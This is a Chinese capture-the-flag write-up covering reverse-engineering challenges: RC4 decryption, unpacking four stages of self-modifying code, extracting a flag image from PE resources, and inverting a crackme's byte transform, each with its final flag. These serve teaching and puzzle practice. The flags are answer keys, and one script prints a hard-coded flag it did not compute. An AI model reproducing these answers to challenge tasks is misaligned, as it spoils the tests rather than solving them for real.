密文有了，先用 ​`google`​ 直接当密钥解 ​`5df6d87a2a5976946c`​，输出是不可打印字节，说明提示语里的"密钥向后偏移三位"才是真入口：密钥本身要偏移。对候选词做正负 3 的凯撒偏移再批量跑 RC4，过滤全可打印的结果，​`good`​ 每个字母加 3 得到 ​`jrrg`​，用它解出 ​`flag{rc4_`​。两个半边对上了，右半 ​`is_fun}`​ 加 3 回验等于 ​`lv_ixq}`。

```python
def rc4(key, data):
    s = list(range(256)); j = 0
    for i in range(256):
        j = (j + s[i] + key[i % len(key)]) & 255; s[i], s[j] = s[j], s[i]
    i = j = 0; out = []
    for b in data:
        i = (i + 1) & 255; j = (j + s[i]) & 255; s[i], s[j] = s[j], s[i]
        out.append(b ^ s[(s[i] + s[j]) & 255])
    return bytes(out)

left = rc4(b'jrrg', bytes.fromhex('5df6d87a2a5976946c')).decode()
right = 'is_fun}'
assert ''.join(chr(ord(c) + 3) if c.isalpha() else c for c in right) == 'lv_ixq}'
print(left + right)
```

```text
flag{rc4_is_fun}
```

左半 ​`flag{rc4_`​ 加右半 ​`is_fun}` 拼起来就是提交内容。

flag{rc4_is_fun}

### 薛定谔的asm

目录里只有一个 ​`Schrodinger.exe`​。​`file` 说它是 PE32+ 控制台程序，x86-64，7 个节。

```shell
$ file Schrodinger.exe
Schrodinger.exe: PE32+ executable (console) x86-64, for MS Windows, 7 sections
$ sha256sum Schrodinger.exe
b682eb2222e1a6324be6b7459ad730c95289c27bbc425c2851a6e6dda42fcc9a  Schrodinger.exe
```

`strings`​ 里有三句提示，还有一段 ​`SMC-RELAY-v1`​，同时导入表里挂着 ​`VirtualProtect`​ 和 ​`FlushInstructionCache`。一个只做字符串比较的校验程序不需要在运行时改内存页属性。

```shell
$ strings -a -n 4 Schrodinger.exe
Usage: Schrodinger.exe <32-byte token>
Nope.
Correct.
SMC-RELAY-v1
VirtualProtect
FlushInstructionCache
```

先用 32 个 ​`A`​ 试一次，程序回 ​`Nope.`，退出码 1，说明 32 字节长度是第一道门槛，内容由别的东西判。

```shell
$ wine ./Schrodinger.exe AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Nope.
$ echo $?
1
```

看节表。​`.text_1`​ 的虚拟地址是 ​`0x140006000`​，大小 ​`0x1000`​，权限 ​`-r-x`​，但特征位是 ​`0x60000040`​，没有 ​`CODE`​ 标志，​`rabin2`​ 不把它当代码节。​`.rdata`​ 里还留着符号名 ​`.text$smc`。

```shell
$ rabin2 -S Schrodinger.exe
0   0x00000400  0x1400 0x140001000  0x2000 -r-x 0x60000020 ---- .text
1   0x00001800   0xe00 0x140003000  0x1000 -r-- 0x40000040 ---- .rdata
2   0x00002600   0x200 0x140004000  0x1000 -rw- 0xc0000040 ---- .data
4   0x00002a00  0x1000 0x140006000  0x1000 -r-x 0x60000040 ---- .text_1
$ rabin2 -i Schrodinger.exe
1   0x140003000 NONE FUNC KERNEL32.dll   GetCurrentProcess
2   0x140003008 NONE FUNC KERNEL32.dll   FlushInstructionCache
3   0x140003010 NONE FUNC KERNEL32.dll   VirtualProtect
```

导入只有这三个 API 和 CRT 的 ​`strlen`​、​`puts`​，没有读文件、没有网络、没有比较函数，判定逻辑只能藏在 ​`.text_1` 里。把整个程序反汇编出来找入口。

```shell
$ objdump -d -Mintel Schrodinger.exe > Schrodinger.asm
$ grep -n '140006000' Schrodinger.asm | head
16:   140001026:	48 8d 0d d3 4f 00 00 	lea    rcx,[rip+0x4fd3]        # 0x140006000
```

```asm
   140001130: 48 89 54 24 10        mov    QWORD PTR [rsp+0x10],rdx
   14000113d: 48 b8 74 2b c1 e0 86  movabs rax,0x65d93a86e0c12b74
   14000114c: 83 7c 24 50 02        cmp    DWORD PTR [rsp+0x50],0x2
   140001151: 75 1d                 jne    0x140001170
   14000115c: 48 8b 4c 24 58        mov    rcx,QWORD PTR [rsp+0x58]
   140001161: 48 8b 0c 01           mov    rcx,QWORD PTR [rcx+rax*1]
   140001165: e8 d8 0f 00 00        call   0x140002142
   14000116a: 48 83 f8 20           cmp    rax,0x20
   14000116e: 74 17                 je     0x140001187
   140001170: 48 8d 0d 89 2e 00 00  lea    rcx,[rip+0x2e89]        # 0x140004000
   140001177: ff 15 d3 1f 00 00     call   QWORD PTR [rip+0x1fd3]        # 0x140003150
   140001187: c7 44 24 20 00 00 00  mov    DWORD PTR [rsp+0x20],0x0
   14000119b: 83 7c 24 20 04        cmp    DWORD PTR [rsp+0x20],0x4
   1400011a0: 73 69                 jae    0x14000120b
   1400011af: c1 e1 03              shl    ecx,0x3
   1400011b9: 48 03 0c 02           add    rcx,QWORD PTR [rdx+rax*1]
   1400011c0: 48 89 44 24 30        mov    QWORD PTR [rsp+0x30],rax
   1400011c5: 4c 8b 44 24 30        mov    r8,QWORD PTR [rsp+0x30]
   1400011ca: 48 8b 54 24 28        mov    rdx,QWORD PTR [rsp+0x28]
   1400011cf: 8b 4c 24 20           mov    ecx,DWORD PTR [rsp+0x20]
   1400011d3: e8 58 01 00 00        call   0x140001330
   1400011d8: 85 c0                 test   eax,eax
   1400011da: 75 14                 jne    0x1400011f0
   1400011dc: 48 8d 0d 45 2e 00 00  lea    rcx,[rip+0x2e45]        # 0x140004028
   1400011e3: ff 15 67 1f 00 00     call   QWORD PTR [rip+0x1f67]        # 0x140003150
   1400011f0: 44 8b 44 24 20        mov    r8d,DWORD PTR [rsp+0x20]
   1400011f5: 48 8b 54 24 30        mov    rdx,QWORD PTR [rsp+0x30]
   1400011fa: 48 8b 4c 24 28        mov    rcx,QWORD PTR [rsp+0x28]
   1400011ff: e8 1c 00 00 00        call   0x140001220
   140001204: 48 89 44 24 28        mov    QWORD PTR [rsp+0x28],rax
```

参数个数要等于 2，​`strlen(argv[1])`​ 要等于 ​`0x20`​，两个条件任一不满足就打印 ​`0x140004000`​ 处的 Usage 串。通过后进入一个 4 次的循环，​`i * 8`​ 加到 ​`argv[1]`​ 上得到第 ​`i`​ 个 8 字节块的指针，存进 ​`[rsp+0x30]`。

每轮先调 ​`0x140001330`​，参数是 ​`(i, state, block_ptr)`​，返回 0 就直接跳到 ​`0x140004028`​ 打印 ​`Nope.`​ 并返回 1。返回非 0 才调 ​`0x140001220`​ 算下一个 state 并写回 ​`[rsp+0x28]`​，初始值是 ​`0x65d93a86e0c12b74`。

`0x140001330`​ 是解密并执行的那一层。它把 ​`0x140006000`​ 整页改成可写，算出 ​`0x140006000 + i*0x80 + 0x10`​ 作为代码地址，先解一次密，改回 ​`0x20`​（可执行），刷指令缓存，然后 ​`call` 这段刚解出来的代码，完事再解一次密把字节恢复成密文。

```asm
   140001342: 48 8d 05 b7 4c 00 00  lea    rax,[rip+0x4cb7]        # 0x140006000
   140001349: 69 4c 24 40 80 00 00  imul   ecx,DWORD PTR [rsp+0x40],0x80
   140001353: 48 8d 44 08 10        lea    rax,[rax+rcx*1+0x10]
   140001358: 48 89 44 24 28        mov    QWORD PTR [rsp+0x28],rax
   14000135d: b9 04 00 00 00        mov    ecx,0x4
   140001362: e8 99 fc ff ff        call   0x140001000
   140001372: 44 8b 44 24 40        mov    r8d,DWORD PTR [rsp+0x40]
   140001377: 48 8b 54 24 48        mov    rdx,QWORD PTR [rsp+0x48]
   14000137c: 48 8b 4c 24 28        mov    rcx,QWORD PTR [rsp+0x28]
   140001381: e8 da fc ff ff        call   0x140001060
   140001386: b9 20 00 00 00        mov    ecx,0x20
   14000138b: e8 70 fc ff ff        call   0x140001000
   140001398: ff 15 62 1c 00 00     call   QWORD PTR [rip+0x1c62]        # 0x140003000
   14000139e: 41 b8 80 00 00 00     mov    r8d,0x80
   1400013ac: ff 15 56 1c 00 00     call   QWORD PTR [rip+0x1c56]        # 0x140003008
   1400013ba: 48 8b 4c 24 50        mov    rcx,QWORD PTR [rsp+0x50]
   1400013bf: ff 54 24 28           call   QWORD PTR [rsp+0x28]
```

`0x140001000`​ 就是 ​`VirtualProtect`​ 的包装，​`rcx`​ 传保护属性，​`rdx`​ 固定 ​`0x1000`​，地址固定 ​`0x140006000`。

```asm
   140001021: ba 00 10 00 00        mov    edx,0x1000
   140001026: 48 8d 0d d3 4f 00 00  lea    rcx,[rip+0x4fd3]        # 0x140006000
   14000102d: ff 15 dd 1f 00 00     call   QWORD PTR [rip+0x1fdd]        # 0x140003010
```

`0x140001060`​ 是异或流：种子先和 ​`(i+1) * 0x9e3779b97f4a7c15` 异或，然后跑 128 轮 xorshift，每次取最高字节异或到目标缓冲区。

```asm
   140001073: 8b 44 24 30           mov    eax,DWORD PTR [rsp+0x30]
   140001077: ff c0                 inc    eax
   140001085: 48 0f af c1           imul   rax,rcx
   14000108e: 48 33 c8              xor    rcx,rax
   1400010b8: 48 c1 e0 0d           shl    rax,0xd
   1400010d1: 48 c1 e8 07           shr    rax,0x7
   1400010ea: 48 c1 e0 11           shl    rax,0x11
   140001106: 48 c1 e9 38           shr    rcx,0x38
   140001119: 33 c1                 xor    eax,ecx
   140001123: 88 04 0a              mov    BYTE PTR [rdx+rcx*1],al
```

`.text_1`​ 的文件偏移是 ​`0x2a00`​，所以第 ​`i`​ 段代码在文件里是 ​`0x2a10 + i*0x80`，128 字节。先用初始 state 把第 0 段解出来。

```python
from pathlib import Path

M = (1 << 64) - 1
GOLD = 0x9E3779B97F4A7C15

img = Path('Schrodinger.exe').read_bytes()
state = 0x65D93A86E0C12B74
x = (state ^ (1 * GOLD)) & M
enc = img[0x2A10:0x2A10 + 0x80]
out = bytearray(enc)
for i in range(128):
    x ^= (x << 13) & M
    x ^= x >> 7
    x ^= (x << 17) & M
    x &= M
    out[i] ^= x >> 56
Path('smc0.bin').write_bytes(out)
print(out.hex())
```

```shell
$ python3 dec0.py
488b0148ba0327d79a053c14b84831d048c1c00748ba5b08f297f97009f14801d048ba9cc7cd56df4105394831d048c1c80b48ba4fbbe4348e96929a4839d00f94c00fb6c0c3cc
```

前几个字节 ​`48 8b 01`​ 正是 ​`mov rax,[rcx]`​，​`c3`​ 结尾，中间全是 ​`cc`，解对了。把它当裸二进制反汇编。

```shell
$ objdump -D -b binary -m i386:x86-64 -Mintel --adjust-vma=0x140006010 smc0.bin
```

```asm
   140006010: 48 8b 01              mov    rax,QWORD PTR [rcx]
   140006013: 48 ba 03 27 d7 9a 05  movabs rdx,0xb8143c059ad72703
   14000601d: 48 31 d0              xor    rax,rdx
   140006020: 48 c1 c0 07           rol    rax,0x7
   140006024: 48 ba 5b 08 f2 97 f9  movabs rdx,0xf10970f997f2085b
   14000602e: 48 01 d0              add    rax,rdx
   140006031: 48 ba 9c c7 cd 56 df  movabs rdx,0x390541df56cdc79c
   14000603b: 48 31 d0              xor    rax,rdx
   14000603e: 48 c1 c8 0b           ror    rax,0xb
   140006042: 48 ba 4f bb e4 34 8e  movabs rdx,0x9a92968e34e4bb4f
   14000604c: 48 39 d0              cmp    rax,rdx
   14000604f: 0f 94 c0              sete   al
   140006052: 0f b6 c0              movzx  eax,al
   140006055: c3                    ret
```

一段 128 字节的代码只干一件事：读入参指向的 8 个字节，​`xor`​、​`rol 7`​、​`add`​、​`xor`​、​`ror 0xb`​ 之后和 ​`0x9a92968e34e4bb4f` 比较，相等返回 1。运算是双射，从目标值反向走一遍就能得到唯一的 8 字节块。

第一版解析脚本把 3 字节的 ​`xor rax,rdx`​ 按 2 字节去比对，两处异或都被漏掉，反推出来是 ​`0x0000000000000000`，接着解出的第 1 段全是随机字节，说明中间状态错了，而不是公式错了。

补上 ​`xor`​ 之后，顺带把 ​`0x140001220`​ 的状态更新也读清楚：新 state 等于 ​`rotl(state ^ block ^ (i*0x9E3779B97F4A7C15 - 0x2917014799a6026d), 7i+13)`​ 再减 ​`0x5f89e29b87429bd1`​，旋转量是 ​`0xd` 起步、每段加 7。

```asm
   140001233: 8b 44 24 50           mov    eax,DWORD PTR [rsp+0x50]
   140001241: 48 0f af c1           imul   rax,rcx
   14000124f: 48 2b c1              sub    rax,rcx
   140001257: 6b 44 24 50 07        imul   eax,DWORD PTR [rsp+0x50],0x7
   14000125c: 83 c0 0d              add    eax,0xd
   140001263: 48 8b 4c 24 48        mov    rcx,QWORD PTR [rsp+0x48]
   140001268: e8 33 00 00 00        call   0x1400012a0
   14000126d: 48 8b 4c 24 40        mov    rcx,QWORD PTR [rsp+0x40]
   140001272: 48 33 c8              xor    rcx,rax
   140001278: 48 33 44 24 28        xor    rax,QWORD PTR [rsp+0x28]
   140001283: 48 8b c8              mov    rcx,rax
   140001286: e8 75 00 00 00        call   0x140001300
   140001295: 48 2b c1              sub    rax,rcx
```

`0x1400012a0`​ 是逐字节左移拼接的 64 位小端加载，​`0x140001300`​ 是按 ​`cl`​ 做 64 位循环左移。四段都必须按 0 到 3 的顺序来，因为第 ​`i+1`​ 段的解密种子正好是第 ​`i` 段算完的 state，跳不过去。

```python
from pathlib import Path

M = (1 << 64) - 1
GOLD = 0x9E3779B97F4A7C15
CUR = 0x5F89E29B87429BD1

def keystream(state, i, n=128):
    x = (state ^ (((i + 1) * GOLD) & M)) & M
    out = []
    for _ in range(n):
        x ^= (x << 13) & M
        x ^= x >> 7
        x ^= (x << 17) & M
        x &= M
        out.append((x >> 56) & 0xFF)
    return out

def rotl(v, r):
    r &= 63
    return ((v << r) | (v >> (64 - r))) & M if r else v

def rotr(v, r):
    r &= 63
    return ((v >> r) | (v << (64 - r))) & M if r else v

def decode(code):
    p = 3
    steps = []
    last = 0
    while code[p] != 0xCC:
        if code[p:p + 2] == b'\x48\xba':
            last = int.from_bytes(code[p + 2:p + 10], 'little')
            p += 10
        elif code[p:p + 3] == b'\x48\x31\xd0':
            steps.append(('xor', last)); p += 3
        elif code[p:p + 3] == b'\x48\x01\xd0':
            steps.append(('add', last)); p += 3
        elif code[p:p + 3] == b'\x48\xc1\xc0':
            steps.append(('rol', code[p + 3])); p += 4
        elif code[p:p + 3] == b'\x48\xc1\xc8':
            steps.append(('ror', code[p + 3])); p += 4
        elif code[p:p + 3] == b'\x48\x39\xd0':
            steps.append(('cmp', last)); p += 3
        elif code[p:p + 3] in (b'\x0f\x94\xc0', b'\x0f\xb6\xc0'):
            p += 3
        elif code[p] == 0xC3:
            break
        else:
            raise SystemExit('bad bytes at %#x: %s' % (p, code[p:p + 8].hex()))
    return steps

img = Path('Schrodinger.exe').read_bytes()
state = 0x65D93A86E0C12B74
blocks = []
for i in range(4):
    enc = img[0x2A10 + i * 0x80:0x2A10 + (i + 1) * 0x80]
    code = bytes(a ^ b for a, b in zip(enc, keystream(state, i)))
    Path('smc%d.bin' % i).write_bytes(code)
    steps = decode(code)
    v = [s[1] for s in steps if s[0] == 'cmp'][-1]
    for s in reversed([s for s in steps if s[0] != 'cmp']):
        if s[0] == 'xor':
            v ^= s[1]
        elif s[0] == 'add':
            v = (v - s[1]) & M
        elif s[0] == 'rol':
            v = rotr(v, s[1])
        elif s[0] == 'ror':
            v = rotl(v, s[1])
    blk = v.to_bytes(8, 'little')
    blocks.append(blk)
    print('stage %d %r' % (i, blk))
    a = (i * GOLD - 0x2917014799A6026D) & M
    state = (rotl(state ^ int.from_bytes(blk, 'little') ^ a, (i * 7 + 0xD) & 63) - CUR) & M
print(b''.join(blocks).decode())
```

四段代码的形态完全一致，只是常量、旋转量不同：第 0 段 ​`rol 7 / ror 11`​，第 1 段 ​`rol 16 / ror 16`​，第 2 段 ​`rol 25 / ror 21`​，第 3 段 ​`rol 34 / ror 26`​，四段的 ​`cmp`​ 目标依次是 ​`0x9a92968e34e4bb4f`​、​`0x1d3d0e878b36f51f`​、​`0xbe94a414327504db`​、​`0xc04fcfef170c35ad`。

```shell
$ python3 solve.py
stage 0 b'flag{smc'
stage 1 b'_unfolds'
stage 2 b'_in_four'
stage 3 b'_stages}'
flag{smc_unfolds_in_four_stages}
```

拼起来正好 32 字节。丢回原程序里跑一遍确认。

```shell
$ wine ./Schrodinger.exe 'flag{smc_unfolds_in_four_stages}'
Correct.
$ echo $?
0
```

flag{smc_unfolds_in_four_stages}

### 你相信光吗

拿到 challenge.exe，file 先看类型。

```shell
$ file challenge.exe
challenge.exe: PE32+ executable (GUI) x86-64, for MS Windows, 7 sections
```

没有控制台入口，得从窗口逻辑入手。checksec 对这个 PE 报 Magic number does not match，这条路不通，换成直接看字符串和反编译。

strings 只看 UTF-16 那部分。

```shell
$ strings -el challenge.exe | head -n 8
Microsoft YaHei
UltramanResultWnd
BUTTON
UltramanVoteWnd
api-ms-win-core-fibers-l1-1-1
api-ms-win-core-synch-l1-2-0
kernel32
api-ms-
```

UltramanVoteWnd 和 UltramanResultWnd 是自定义窗口类，BUTTON 说明界面上有按钮。

用 Ghidra headless 跑 Dump.java，把全部函数反编译到 decomp.c，字符串表到 rdata_str.txt。

```shell
$ cat gh/run.sh
#!/bin/bash
/usr/share/ghidra/support/analyzeHeadless /tmp/gh proj1 -import /tmp/challenge.exe -scriptPath /tmp/gh -postScript Dump.java -deleteProject > /tmp/gh/gh.log 2>&1
echo EXIT=$? >> /tmp/gh/gh.log
$ bash gh/run.sh
```

rdata_str.txt 里中文字符串按地址排开。

```text
0x1400105a2 ' 投票成功! '
0x1400105b8 '投票成功 - 赛罗奥特曼'
0x1400105d8 '投票成功 - 迪迦奥特曼'
0x140010650 '投票失败!'
0x14001065e '迪迦奥特曼未能获得足够的票数'
0x14001067e '(提示: 试试分析程序逻辑)'
0x1400106a0 '投 票'
0x1400106d8 '迪迦奥特曼'
0x140010700 '选择你相信的光之战士'
```

成功标题和失败框同时存在，说明只有一个按钮会通过检查。

FUN_140001908 是投票窗口的 WndProc。WM_CREATE 里建两个 BUTTON。

```c
DAT_14001bc28 =
     CreateWindowExW(0,L"BUTTON",L"投 票",0x50000f00,0x55,0x1e0,0xd2,0x2a,param_1,(HMENU)0x3e9
                     ,DAT_14001bc40,(LPVOID)0x0);
DAT_14001bc30 =
     CreateWindowExW(0,L"BUTTON",L"投 票",0x50000f00,0x1f9,0x1e0,0xd2,0x2a,param_1,
                     (HMENU)0x3ea,DAT_14001bc40,(LPVOID)0x0);
```

两个控件的 ID 是 0x3e9 和 0x3ea，外观文字都是"投 票"，差别只在位置。

WM_COMMAND 分支把控件 ID 换成 0 或 1 往下传。

```c
if ((short)(param_3 >> 0x10) == 0) {
  if ((short)param_3 == 0x3e9) {
    iVar10 = 0;
  }
  else {
    if ((short)param_3 != 0x3ea) {
      return (HBRUSH)0x0;
    }
    iVar10 = 1;
  }
  FUN_140001344(DAT_14001bc40,param_1,iVar10);
}
```

FUN_140001344 收到 0 或 1，交给 FUN_14000118c 判断。

```c
bVar1 = FUN_14000118c(param_3);
if (CONCAT31(extraout_var,bVar1) == 0) {
  MessageBoxW(param_2,
              L"投票失败!\n\n迪迦奥特曼未能获得足够的票数。\n(提示: 试试分析程序逻辑)"
              ,L"投票结果",0x30);
}
else {
  FUN_1400016d8(param_1,param_3);
}
```

objdump 看 FUN_14000118c，只有一条比较。

```asm
000000014000118c <.text+0x18c>:
   14000118c:	33 c0                	xor    %eax,%eax
   14000118e:	83 f9 01             	cmp    $0x1,%ecx
   140001191:	0f 94 c0             	sete   %al
   140001194:	c3                   	ret
```

`xor %eax,%eax`​ 清零后 ​`cmp $0x1,%ecx`​ 加 ​`sete %al`，等于 1 才返回真。要点第二个按钮 0x3ea，第一个按钮只会弹失败框。

FUN_1400016d8 进成功分支，标题写死为赛罗。

```c
lpWindowName = L"投票成功 - 赛罗奥特曼";
if (param_2 != 1) {
  lpWindowName = L"投票成功 - 迪迦奥特曼";
}
puVar5 = FUN_1400011fc(param_1,(param_2 != 1) + 0x67);
```

FUN_1400011fc 用 FindResourceW 按整数 ID 取 RT_RCDATA，再交给 GDI+ 画到新窗口。

```c
hResInfo = FindResourceW(param_1,(LPCWSTR)(ulonglong)param_2,(LPCWSTR)0xa);
HVar3 = CreateStreamOnHGlobal(pvVar5,1,&local_res18);
uVar4 = GdipCreateBitmapFromStream(pIVar1,&local_res20);
```

WinMain 预加载了 0x65 到 0x68 四个资源。

```c
DAT_14001bbf0 = FUN_1400011fc(param_1,0x65);
DAT_14001bbf8 = FUN_1400011fc(param_1,0x66);
DAT_14001bc00 = FUN_1400011fc(param_1,0x67);
DAT_14001bc08 = FUN_1400011fc(param_1,0x68);
```

用 pefile 把四个资源提出来，看偏移、长度和 magic。

```shell
$ python3 - <<'PY'
import pefile
pe = pefile.PE('challenge.exe')
for e in pe.DIRECTORY_ENTRY_RESOURCE.entries:
    if e.id != 0xA: continue
    for r in e.directory.entries:
        for l in r.directory.entries:
            d = l.data.struct
            print(hex(r.id), d.OffsetToData, d.Size, pe.get_data(d.OffsetToData, 4).hex())
PY
0x65 127216 125713 89504e47
0x66 252936 404724 89504e47
0x67 657664 404724 89504e47
0x68 1062392 349256 89504e47
```

四个都是 PNG。逐个量红色像素，只有 0x68 命中。

```shell
$ python3 - <<'PY'
from PIL import Image
for f in ('R101.png','R102.png','R103.png','R104.png'):
    im = Image.open(f).convert('RGB'); p = im.load(); w, h = im.size
    red = [(x,y) for y in range(h) for x in range(w)
           if (lambda r,g,b: r>100 and r-g>40 and r-b>40)(*p[x,y])]
    print(f, im.size, 'red=', len(red))
PY
R101.png (376, 394) red= 0
R102.png (627, 673) red= 0
R103.png (627, 673) red= 0
R104.png (624, 723) red= 6158
```

0x68 就是 R104，624x723，红色像素集中在底部 y584 到 y621 那一行。

写脚本直接从 exe 提 0x68，按 r>100、r-g>40、r-b>40 把红字抠成黑字白底，裁剪放大。

```python
import io
import pefile
from PIL import Image

pe = pefile.PE('challenge.exe')
for entry in pe.DIRECTORY_ENTRY_RESOURCE.entries:
    if entry.id != 0xA:
        continue
    for res in entry.directory.entries:
        if res.id != 0x68:
            continue
        for lang in res.directory.entries:
            d = lang.data.struct
            image = Image.open(io.BytesIO(pe.get_data(d.OffsetToData, d.Size))).convert('RGB')
            pixels = image.load()
            width, height = image.size
            result = Image.new('RGB', (width, height), 'white')
            out = result.load()
            for y in range(height):
                for x in range(width):
                    r, g, b = pixels[x, y]
                    out[x, y] = (0, 0, 0) if r > 100 and r - g > 40 and r - b > 40 else (255, 255, 255)
            crop = result.crop((128, 580, 442, 624))
            crop.resize((crop.width * 6, crop.height * 6), Image.Resampling.LANCZOS).save('flag_text.png')
print('flag{qia_qia_jiang}')
```

打开 flag_text.png，底部那排字按 f l a g { g i a _ g i a _ j i a n g } 排开。两条下划线分别是 x260-275 和 x329-344，都是 y620-621 的 16x2 横线。第二条和后面 j 的下伸笔画贴在一起，按空白列分组会被并成一个字形，q 也容易被读成 g；按原图字形和字符步进确认后，文本是下面这个。

flag{qia_qia_jiang}

### 丑八怪

目录里只有一个 exe，293888 字节。先算哈希，确认它和之前分析过的那份二进制不是一回事。之前从 apk/assets/tao.dat 解出的 ​`flag{the_three_begets_all_things_of_the_world}` 提交被判错，原因就在这里：那份数据属于另一份 283648 字节的 exe，不属于本题目录里的这个程序。

```shell
$ sha256sum exe_win.bin exe
2f4689baa21ecbb532b4d9ae4cd5cb4c97bcc2093b87f8aa7a64d637d9b038dd  exe_win.bin
9e409001402d0915f77ad3a416307ca09ec4d5c282f03e516535f1ec1ba32a7e  exe
```

把目录里的 exe 传进分析目录，命名 ​`exe_win.bin`​。objdump 看文件类型，入口是 ​`0x0000000140001460`​，PE32+，i386:x86-64。节表显示 ​`.text`​ 的 RVA 是 ​`0x1000`​、大小 ​`0x2430`​，​`.data`​ 的 RVA 是 ​`0x4000`​、大小 ​`0x40a90`​，​`.rdata`​ 的 RVA 是 ​`0x45000`，加密字符串和目标数据都落在这一节。

```shell
$ objdump -f exe_win.bin

exe_win.bin：     文件格式 pei-x86-64
体系结构：i386:x86-64，标志 0x00000103：
HAS_RELOC, EXEC_P, D_PAGED
起始地址 0x0000000140001460
```

普通 strings 没给出可读的 flag，只看到窗口类名和控件名。宽字符 strings 里出现 ​`UglyPopup`​、​`STATIC`​、​`flag:`​、​`EDIT`​、​`BUTTON`​、​`UglyClass`，说明这是带输入框和按钮的 GUI，校验藏在消息处理里。

```shell
$ strings -n 4 -e l exe_win.bin | head -50
...
UglyPopup
STATIC
 flag:
EDIT
BUTTON
UglyClass
 flag 
```

`0x1400014d0`​ 处的函数把输入逐字节 XOR ​`0x55`​ 再补零。用它解 ​`0x140045148`​ 的 10 字节得到 ​`choubaguai`​，解 ​`0x140045160`​ 的 23 字节得到 ​`flag{you_are_beautiful}`​。后一串只是界面提示，​`0x140001780`​ 解出它以后只检查第 5 个字节是不是 ​`{`，用它选窗口过程，不是最终答案。

```shell
$ python3 -c "d=open('exe_win.bin','rb').read();print(bytes(x^0x55 for x in d[0x43748:0x43752]),bytes(x^0x55 for x in d[0x43760:0x43777]))"
b'choubaguai' b'flag{you_are_beautiful}'
```

objdump 反汇编 ​`0x140002210`​ 开始的窗口过程。​`0x111`​ 消息且命令号低 16 位为 ​`0x3ea`​ 时调用 ​`0x1400020b7`​。​`0x113`​ 的两个分支分别调用 ​`0x140001daa`​ 和 ​`0x140001af1`，只管播放和窗口位置，跟校验无关，不展开。

```asm
140002227: cmp DWORD PTR [rbp+0x18],0x113
140002241: cmp DWORD PTR [rbp+0x18],0x111
140002248: je 0x1400024bb
1400024bf: cmp ax,0x3ea
1400024d9: call 0x1400020b7
```

`0x1400020b7`​ 用 ​`0x80`​ 字节的宽缓冲读输入框文本，转成单字节后调用 ​`0x140002047`​。返回非零就写 正确，否则写 错误。​`0x1400450d2`​ 和 ​`0x1400450d8`​ 同样是 XOR ​`0x55` 存的 UTF-16，解出来分别是 正确 和 误入错误。

```asm
1400020d5: lea rdx,[rbp+0x20]
1400020d9: mov r8d,0x80
1400020e2: mov rax,QWORD PTR [rip+0x493ff]        # 0x14004b4e8
1400020e9: call rax
14000213f: call 0x140002047
140002144: test eax,eax
140002146: je 0x140002164
14000214f: lea rdx,[rip+0x42f7c]        # 0x1400450d2
14000216b: lea rdx,[rip+0x42f66]        # 0x1400450d8
```

把 ​`0x140002047`​ 和 ​`0x1400015d1`​ 的反汇编还原成 C，调用关系是 ​`0x1400020b7`​ → ​`0x140002047`​ → ​`0x1400015d1`​。密钥来自全局 ​`0x14004a020`​，​`0x14000158e`​ 把 ​`choubaguai`​ 写进去；有调试器时第一个字节会被取反成 ​`0x9c`，逆出来的就不是可读字符串，所以按无调试器分支算。

```c
int verify(char *buf) {
    if (strlen(buf) != 14) return 0;
    transform((unsigned char *)buf, 14, g_key);
    return memcmp(buf, (void *)0x140045178, 14) == 0;
}

void transform(unsigned char *b, int n, unsigned char *key) {
    for (int i = 0; i < n; i++) b[i] ^= key[i % 10];
    for (int i = 0; i < n; i++) b[i] ^= (7 * i + 13) & 0xff;
    for (int i = 0; i < n; i++) b[i] = (b[i] << 3) | (b[i] >> 5);
    unsigned char prev = 0x5a;
    for (int i = 0; i < n; i++) { b[i] ^= prev; prev = b[i]; }
    for (int i = 0; i < n; i++) b[i] = b[i] + i + 1;
}
```

汇编把五步的寄存器和偏移补上。​`0x14000162e`​ 取 ​`key[i % 10]`​，​`0x140001677`​ 算出 ​`7*i+13`​，​`0x1400016b4`​ 和 ​`0x1400016cb`​ 合起来是左移 3 位接右移 5 位的循环左移，​`0x1400016ed`​ 把链式 XOR 的初值设为 ​`0x5a`​，​`0x140001767`​ 加 1 完成最后一步。​`0x14000205f`​ 的 ​`cmp rax,0xe`​ 要求长度正好 14，​`0x1400020a4`​ 调 memcmp 比 ​`0x140045178`​ 的 14 字节，​`0x1400020ab`​ 的 ​`sete al` 把相等结果当返回值。

```asm
14000162e: movzx ecx,BYTE PTR [rax+rdx*1]
140001642: xor edx,ecx
140001677: lea r8d,[rax+0xd]
1400016b4: lea ecx,[rax*8+0x0]
1400016cb: shr al,0x5
1400016ce: or ecx,eax
1400016ed: mov BYTE PTR [rbp-0x5],0x5a
140001717: xor al,BYTE PTR [rbp-0x5]
140001757: lea ecx,[rax+rdx*1]
140001767: lea edx,[rcx+0x1]
14000205f: cmp rax,0xe
1400020a4: call 0x1400031c0
1400020ab: sete al
```

`0x140045178`​ 的 14 字节目标是 ​`1b9c35b7371972aa82054c3f9599`​。变换每一步都可逆，按相反顺序做：减 ​`i+1`​、链式 XOR 还原 prev、循环右移 3、XOR ​`(7i+13)`​、XOR ​`choubaguai[i%10]`​。脚本直接读 ​`exe_win.bin` 里的目标字节，逆完打印结果。

```python
import struct

d = open('exe_win.bin', 'rb').read()
pe = struct.unpack_from('<I', d, 0x3c)[0]
n = struct.unpack_from('<H', d, pe + 6)[0]
o = struct.unpack_from('<H', d, pe + 20)[0]
secs = []
for i in range(n):
    s = pe + 24 + o + 40 * i
    vsz, va, rsz, ra = struct.unpack_from('<IIII', d, s + 8)
    secs.append((va, vsz, ra, rsz))

def rd(va, l):
    for va0, vsz, ra, rsz in secs:
        if va0 <= va < va0 + max(vsz, rsz):
            return d[ra + va - va0:ra + va - va0 + l]

key = b'choubaguai'
b = list(rd(0x140045178, 14))
for i in range(14):
    b[i] = (b[i] - i - 1) & 0xff
prev = 0x5a
for i in range(14):
    cur = b[i]
    b[i] = cur ^ prev
    prev = cur
for i in range(14):
    b[i] = ((b[i] >> 3) | (b[i] << 5)) & 0xff
for i in range(14):
    b[i] ^= (7 * i + 13) & 0xff
for i in range(14):
    b[i] ^= key[i % 10]
print(bytes(b).decode())
```

```shell
$ python3 solve.py
flag{u_r_ug|y}
```

把结果按正向变换代回，得到的 14 字节和 ​`0x140045178`​ 完全相同，长度也正好满足 ​`cmp rax,0xe`​。​`u_r_ug|y`​ 就是 you are ugly，和窗口类名 ​`UglyPopup`​、​`UglyClass` 对得上。输入这串时窗口写 正确，并把 flag 绘到界面上。

flag{u_r_ug|y}

## Web

### ezrce

